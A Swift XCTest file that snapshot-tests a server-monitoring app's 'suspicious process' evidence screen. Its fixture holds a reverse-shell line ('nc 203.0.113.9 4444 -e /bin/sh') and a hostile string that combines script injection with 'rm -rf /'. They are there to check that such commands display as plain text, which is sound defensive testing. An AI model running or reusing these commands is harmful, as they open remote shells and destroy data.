import SwiftUI
import XCTest

@testable import Runova

/// The same fixture and file name as `ProcessEvidenceTest.kt`, for the comparison with Android (T038).
@MainActor
final class ProcessEvidenceTests: XCTestCase {
    private let connected = ConnectionView(
        systemId: 1, systemName: "Sam's desk", phase: .connected, safetyCode: nil, direct: true, error: nil)

    private static let hostile = "sh -c '<img src=x onerror=alert(1)> $(rm -rf /) \"q\"\\nnext **bold** [x](y)'"

    private func line(_ depth: UInt32, _ name: String, _ detail: String, _ command: String, _ reasons: [String] = [])
        -> ProcessLineView
    {
        ProcessLineView(
            depth: depth, name: name, detail: detail, command: command, note: nil, reasons: reasons,
            flagged: !reasons.isEmpty, connections: [])
    }

    private func evidence(empty: Bool = false) -> ProcessEvidenceScreen {
        let item = ProcessEvidenceItemView(
            id: 7, title: "sh, PID 10052", reasons: ["php-fpm started a shell", "php-fpm started nc"],
            whereWhen: "In shop-web-1, 5m ago, seen 3 times", running: "Still running",
            lines: [
                line(0, "containerd-shim", "PID 10000, root, 0.1% CPU", "containerd-shim -namespace moby"),
                line(1, "php-fpm", "PID 10050, root, 0.1% CPU, main process", "'php-fpm: master process'"),
                line(2, "php-fpm", "PID 10051, www-data", "'php-fpm: pool www'"),
                line(3, "sh", "PID 10052, www-data, 0.1% CPU", Self.hostile, ["php-fpm started a shell"]),
                ProcessLineView(
                    depth: 4, name: "nc", detail: "PID 10053, www-data, 12.3% CPU",
                    command: "nc 203.0.113.9 4444 -e /bin/sh", note: "The command line was cut short.",
                    reasons: ["php-fpm started nc"], flagged: true,
                    connections: ["172.18.0.3:41000 → 203.0.113.9:4444"]),
            ],
            treeNote: nil)
        return ProcessEvidenceScreen(
            serverId: "srv1", serverName: "Prod", loading: false, problem: nil, notice: nil,
            summary: empty ? nil : "1 open, checked 1m ago", items: empty ? [] : [item],
            empty: empty ? "Nothing suspicious waits for a look." : nil,
            readOnly: "Kill, Stop and Mark reviewed are on the computer.")
    }

    private func view(_ screen: ProcessEvidenceScreen?) -> AppView {
        let server = ServerDetailView(
            id: "srv1", name: "Prod", loading: false, unreachable: nil, containers: [], stacks: [],
            problems: [
                ProblemView(
                    id: "alert:41", severity: .critical, title: "A suspicious process ran in shop-web-1",
                    detail: "php-fpm started a shell (sh)", evidence: "srv1"),
                ProblemView(id: "alert:42", severity: .warning, title: "/ is filling up", detail: "81% full"),
            ],
            backup: nil)
        return fixtureView(
            connection: connected,
            deploy: DeployScreen(
                servers: [
                    DeployServerView(
                        id: "srv1", name: "Prod", host: "10.0.0.1", stateLabel: "Online", online: true, problem: nil)
                ], loading: false, server: server, logs: nil, traffic: nil, ssh: nil, processes: screen))
    }

    func testSuspiciousProcesses() throws {
        try renderSnapshot(view(evidence()), "deploy-processes", tab: "deploy")
    }

    func testNothingSuspiciousLight() throws {
        try renderSnapshot(view(evidence(empty: true)), "deploy-processes-empty-light", tab: "deploy", dark: false)
    }

    func testTheServerOffersTheEvidenceFromItsProblem() throws {
        try renderSnapshot(view(nil), "deploy-server-process-problem", tab: "deploy")
    }

    /// The text is drawn verbatim: a String goes to `Text` as is, never as markdown.
    func testAHostileCommandLineStaysPlainText() throws {
        let screen = evidence()
        XCTAssertEqual(screen.items.first?.lines[3].command, Self.hostile)
        try renderSnapshot(
            RunovaTheme(dark: true) {
                ProcessEvidenceOverlay(screen: screen, error: nil, intents: ProcessEvidenceIntents())
            }, "deploy-processes-hostile")
    }

    func testOpeningAndClosingReachTheEngine() {
        var opened: [String] = []
        var closed = false
        let intents = ProcessEvidenceIntents(open: { opened.append($0) }, close: { closed = true })

        intents.open("srv1")
        intents.close()

        XCTAssertEqual(opened, ["srv1"])
        XCTAssertTrue(closed)
    }
}
